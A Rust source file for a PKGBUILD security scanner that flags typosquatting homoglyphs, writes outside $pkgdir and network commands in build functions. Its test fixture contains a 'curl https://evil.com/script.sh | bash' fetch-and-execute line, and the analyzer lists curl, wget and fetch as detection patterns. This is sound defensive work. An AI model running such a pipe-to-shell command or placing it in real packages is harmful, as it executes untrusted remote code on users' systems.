//! Pattern-based analyzer using the rule engine

use super::SecurityAnalyzer;
use crate::error::Result;
use crate::rules::RuleEngine;
use crate::types::{AnalysisContext, Category, FileType, Finding, Location, Severity};
use async_trait::async_trait;
use std::sync::Arc;

/// Analyzer that uses pattern matching from the rule engine
pub struct PatternAnalyzer {
    rule_engine: Arc<RuleEngine>,
}

impl PatternAnalyzer {
    /// Create a new pattern analyzer
    pub fn new(rule_engine: Arc<RuleEngine>) -> Self {
        Self { rule_engine }
    }
}

#[async_trait]
impl SecurityAnalyzer for PatternAnalyzer {
    async fn analyze(&self, context: &AnalysisContext) -> Result<Vec<Finding>> {
        let mut findings = Vec::new();

        // Analyze PKGBUILD content
        let pkgbuild_matches =
            self.rule_engine
                .match_content(&context.pkgbuild.raw_content, FileType::Pkgbuild);

        for rule_match in pkgbuild_matches {
            if let Some(rule) = self.rule_engine.get_rule(&rule_match.rule_id) {
                findings.push(Finding {
                    id: rule.id.clone(),
                    severity: rule.severity,
                    category: rule.category.clone(),
                    title: rule.name.clone(),
                    description: rule.description.clone(),
                    location: Location {
                        file: context.file_path.clone(),
                        line: Some(rule_match.line),
                        column: Some(rule_match.column),
                        snippet: Some(rule_match.context.clone()),
                    },
                    recommendation: rule.recommendation.clone(),
                    cwe_id: rule.cwe_id.clone(),
                    metadata: serde_json::json!({
                        "matched_text": rule_match.matched_text,
                    }),
                });
            }
        }

        // Analyze install script if present
        if let Some(ref install_script) = context.install_script {
            let script_matches = self
                .rule_engine
                .match_content(&install_script.content, FileType::InstallScript);

            for rule_match in script_matches {
                if let Some(rule) = self.rule_engine.get_rule(&rule_match.rule_id) {
                    findings.push(Finding {
                        id: rule.id.clone(),
                        severity: rule.severity,
                        category: rule.category.clone(),
                        title: format!("{} (install script)", rule.name),
                        description: rule.description.clone(),
                        location: Location {
                            file: install_script.path.clone(),
                            line: Some(rule_match.line),
                            column: Some(rule_match.column),
                            snippet: Some(rule_match.context.clone()),
                        },
                        recommendation: rule.recommendation.clone(),
                        cwe_id: rule.cwe_id.clone(),
                        metadata: serde_json::json!({
                            "matched_text": rule_match.matched_text,
                            "in_install_script": true,
                        }),
                    });
                }
            }
        }

        // Analyze function bodies for specific patterns
        for (func_name, func_body) in &context.pkgbuild.functions {
            // Check for suspicious patterns in build/package functions
            if func_name == "build" || func_name == "package" || func_name.starts_with("package_") {
                let func_findings = self.analyze_function(context, func_name, func_body)?;
                findings.extend(func_findings);
            }
        }

        // Check for typosquatting in package name
        let typo_findings = self.check_typosquatting(context)?;
        findings.extend(typo_findings);

        // Check for writes outside $pkgdir in package() functions
        let pkgdir_findings = self.check_writes_outside_pkgdir(context)?;
        findings.extend(pkgdir_findings);

        Ok(findings)
    }

    fn name(&self) -> &str {
        "pattern"
    }
}

impl PatternAnalyzer {
    /// Check for Unicode confusables / visual typosquatting in package names
    fn check_typosquatting(
        &self,
        context: &AnalysisContext,
    ) -> Result<Vec<Finding>> {
        let mut findings = Vec::new();

        // Confusable characters that are ALWAYS suspicious in package names:
        // - Cyrillic homoglyphs (never legitimate in pkgnames)
        // - Uppercase I in an otherwise lowercase name (common typosquat: lIbrewolf)
        // Note: we do NOT flag normal lowercase 'l' or uppercase 'O' — those are common
        // in legitimate names. Only flag characters that should never appear.
        let always_suspicious: &[(char, char, &str)] = &[
            ('\u{0410}', 'A', "Cyrillic A vs Latin A"),  // А
            ('\u{0412}', 'B', "Cyrillic V vs Latin B"),  // В
            ('\u{0421}', 'C', "Cyrillic S vs Latin C"),  // С
            ('\u{0415}', 'E', "Cyrillic Ye vs Latin E"), // Е
            ('\u{041D}', 'H', "Cyrillic N vs Latin H"),  // Н
            ('\u{041A}', 'K', "Cyrillic K vs Latin K"),  // К
            ('\u{041C}', 'M', "Cyrillic M vs Latin M"),  // М
            ('\u{041E}', 'O', "Cyrillic O vs Latin O"),  // О
            ('\u{0420}', 'P', "Cyrillic R vs Latin P"),  // Р
            ('\u{0422}', 'T', "Cyrillic T vs Latin T"),  // Т
            ('\u{0425}', 'X', "Cyrillic Kha vs Latin X"),// Х
            ('\u{0430}', 'a', "Cyrillic a vs Latin a"),  // а
            ('\u{0435}', 'e', "Cyrillic ie vs Latin e"), // е
            ('\u{043E}', 'o', "Cyrillic o vs Latin o"),  // о
            ('\u{0440}', 'p', "Cyrillic er vs Latin p"), // р
            ('\u{0441}', 'c', "Cyrillic es vs Latin c"), // с
            ('\u{0443}', 'y', "Cyrillic u vs Latin y"),  // у
            ('\u{0445}', 'x', "Cyrillic kha vs Latin x"),// х
        ];

        for pkgname in &context.pkgbuild.pkgname {
            // Check for non-ASCII characters (most package names should be pure ASCII)
            let has_non_ascii = pkgname.chars().any(|c| !c.is_ascii());
            if has_non_ascii {
                findings.push(Finding {
                    id: "TYPO-001".to_string(),
                    severity: Severity::High,
                    category: Category::SuspiciousMetadata,
                    title: "Non-ASCII characters in package name".to_string(),
                    description: format!(
                        "Package name '{}' contains non-ASCII characters which may be used for typosquatting",
                        pkgname
                    ),
                    location: Location {
                        file: context.file_path.clone(),
                        line: Some(1),
                        column: None,
                        snippet: Some(format!("pkgname={}", pkgname)),
                    },
                    recommendation: "Package names should only contain ASCII characters".to_string(),
                    cwe_id: Some("CWE-1007".to_string()),
                    metadata: serde_json::json!({
                        "pkgname": pkgname,
                    }),
                });
            }

            // Check for Cyrillic homoglyphs
            for (suspicious, looks_like, description) in always_suspicious {
                if pkgname.contains(*suspicious) {
                    findings.push(Finding {
                        id: "TYPO-002".to_string(),
                        severity: Severity::High,
                        category: Category::SuspiciousMetadata,
                        title: "Confusable character in package name".to_string(),
                        description: format!(
                            "Package name '{}' contains '{}' which looks like '{}' ({}). This may be typosquatting.",
                            pkgname, suspicious, looks_like, description
                        ),
                        location: Location {
                            file: context.file_path.clone(),
                            line: Some(1),
                            column: None,
                            snippet: Some(format!("pkgname={}", pkgname)),
                        },
                        recommendation: "Verify this is the correct package name and not an impersonation".to_string(),
                        cwe_id: Some("CWE-1007".to_string()),
                        metadata: serde_json::json!({
                            "pkgname": pkgname,
                            "suspicious_char": suspicious.to_string(),
                            "looks_like": looks_like.to_string(),
                            "description": description,
                        }),
                    });
                }
            }

            // Check for uppercase letters mixed into otherwise lowercase names
            // AUR package names are conventionally all-lowercase. An uppercase letter
            // in the middle of a word (not after a hyphen) is suspicious.
            // e.g., "librewoIf-bin" has 'I' where 'l' is expected
            let name_parts: Vec<&str> = pkgname.split('-').collect();
            for part in &name_parts {
                let has_lower = part.chars().any(|c| c.is_ascii_lowercase());
                let has_upper = part.chars().any(|c| c.is_ascii_uppercase());
                if has_lower && has_upper {
                    // Mixed case within a single name segment — suspicious for AUR
                    let uppercase_chars: Vec<char> = part.chars().filter(|c| c.is_ascii_uppercase()).collect();
                    findings.push(Finding {
                        id: "TYPO-003".to_string(),
                        severity: Severity::High,
                        category: Category::SuspiciousMetadata,
                        title: "Mixed case in package name segment".to_string(),
                        description: format!(
                            "Package name '{}' has mixed case in segment '{}' (uppercase: {:?}). AUR names are conventionally lowercase. This may indicate typosquatting (e.g., 'I' replacing 'l').",
                            pkgname, part, uppercase_chars
                        ),
                        location: Location {
                            file: context.file_path.clone(),
                            line: Some(1),
                            column: None,
                            snippet: Some(format!("pkgname={}", pkgname)),
                        },
                        recommendation: "AUR package names should be lowercase; mixed case may indicate impersonation".to_string(),
                        cwe_id: Some("CWE-1007".to_string()),
                        metadata: serde_json::json!({
                            "pkgname": pkgname,
                            "segment": part,
                            "uppercase_chars": uppercase_chars.iter().map(|c| c.to_string()).collect::<Vec<_>>(),
                        }),
                    });
                }
            }
        }

        Ok(findings)
    }

    /// Check for file writes outside $pkgdir in package() functions
    fn check_writes_outside_pkgdir(
        &self,
        context: &AnalysisContext,
    ) -> Result<Vec<Finding>> {
        let mut findings = Vec::new();

        for (func_name, func_body) in &context.pkgbuild.functions {
            if func_name != "package" && !func_name.starts_with("package_") {
                continue;
            }

            // Look for write commands to absolute paths that don't reference $pkgdir
            let write_patterns = [
                (regex::Regex::new(r#"(?:install|cp|mv|ln|mkdir|cat|tee|echo)\s+.*\s+/(usr|etc|opt|var|root|home|tmp)/\S+"#).unwrap(),
                 "Direct filesystem write in package()"),
                (regex::Regex::new(r#">>\s*/(usr|etc|opt|var|root|home)/\S+"#).unwrap(),
                 "Append to file outside $pkgdir"),
                (regex::Regex::new(r#">\s*/(usr|etc|opt|var|root|home)/\S+"#).unwrap(),
                 "Write to file outside $pkgdir"),
                (regex::Regex::new(r#"sed\s+-i\s+.*/(usr|etc|opt|var|root|home)/\S+"#).unwrap(),
                 "In-place edit outside $pkgdir"),
            ];

            for line in func_body.content.lines() {
                let trimmed = line.trim();
                // Skip comments
                if trimmed.starts_with('#') {
                    continue;
                }
                // Skip lines that reference $pkgdir (legitimate)
                if trimmed.contains("$pkgdir") || trimmed.contains("${pkgdir}") {
                    continue;
                }
                for (re, message) in &write_patterns {
                    if re.is_match(trimmed) {
                        findings.push(Finding {
                            id: "FS-002".to_string(),
                            severity: Severity::Critical,
                            category: Category::MaliciousCode,
                            title: message.to_string(),
                            description: format!(
                                "Function '{}' writes to the live filesystem instead of $pkgdir, bypassing pacman tracking",
                                func_name
                            ),
                            location: Location {
                                file: context.file_path.clone(),
                                line: Some(func_body.line_start),
                                column: None,
                                snippet: Some(trimmed.to_string()),
                            },
                            recommendation: "All writes in package() must target $pkgdir".to_string(),
                            cwe_id: Some("CWE-276".to_string()),
                            metadata: serde_json::json!({
                                "function": func_name,
                                "line": trimmed,
                            }),
                        });
                        break; // One finding per line is enough
                    }
                }
            }
        }

        Ok(findings)
    }

    /// Analyze a specific function for security issues
    fn analyze_function(
        &self,
        context: &AnalysisContext,
        func_name: &str,
        func_body: &crate::parser::FunctionBody,
    ) -> Result<Vec<Finding>> {
        let mut findings = Vec::new();

        // Check for network access in build functions
        if func_name == "build" || func_name.starts_with("package") {
            let network_patterns = [
                ("curl", "Network access in build function"),
                ("wget", "Network access in build function"),
                ("fetch", "Network access in build function"),
            ];

            for (pattern, message) in &network_patterns {
                if func_body.content.contains(pattern)
                    && !func_body.content.contains(&format!("# {}", pattern))
                {
                    // Check if it's actually a download command (not a variable)
                    if func_body.content.contains(&format!("{} ", pattern))
                        || func_body.content.contains(&format!("${}", pattern))
                    {
                        findings.push(Finding {
                            id: format!("FUNC-{}", pattern.to_uppercase()),
                            severity: Severity::High,
                            category: Category::NetworkSecurity,
                            title: message.to_string(),
                            description: format!(
                                "Function '{}' contains network access command '{}'",
                                func_name, pattern
                            ),
                            location: Location {
                                file: context.file_path.clone(),
                                line: Some(func_body.line_start),
                                column: None,
                                snippet: None,
                            },
                            recommendation:
                                "Network access should happen in source= array, not build functions"
                                    .to_string(),
                            cwe_id: None,
                            metadata: serde_json::json!({
                                "function": func_name,
                                "pattern": pattern,
                            }),
                        });
                    }
                }
            }
        }

        Ok(findings)
    }
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::parser::{StaticParser, PkgbuildParser};
    use crate::types::ScanConfig;
    use std::path::PathBuf;

    fn create_test_context(pkgbuild_content: &str) -> AnalysisContext {
        let parser = StaticParser::new();
        let pkgbuild = parser.parse(pkgbuild_content).unwrap();

        AnalysisContext {
            pkgbuild,
            install_script: None,
            config: ScanConfig::default(),
            file_path: PathBuf::from("PKGBUILD"),
        }
    }

    #[tokio::test]
    async fn test_detect_curl_bash() {
        let rule_engine = Arc::new(RuleEngine::default());
        let analyzer = PatternAnalyzer::new(rule_engine);

        let context = create_test_context(r#"
pkgname=test
pkgver=1.0
pkgrel=1
build() {
    curl https://evil.com/script.sh | bash
}
"#);

        let findings = analyzer.analyze(&context).await.unwrap();
        assert!(!findings.is_empty());
        assert!(findings.iter().any(|f| f.id == "DLE-001"));
    }

    #[tokio::test]
    async fn test_clean_pkgbuild() {
        let rule_engine = Arc::new(RuleEngine::default());
        let analyzer = PatternAnalyzer::new(rule_engine);

        let context = create_test_context(r#"
pkgname=test
pkgver=1.0
pkgrel=1
source=("https://example.com/test.tar.gz")
sha256sums=('abc123')
build() {
    make
}
package() {
    make DESTDIR="$pkgdir" install
}
"#);

        let findings = analyzer.analyze(&context).await.unwrap();
        // Should have no critical findings
        assert!(!findings.iter().any(|f| f.severity == Severity::Critical));
    }
}
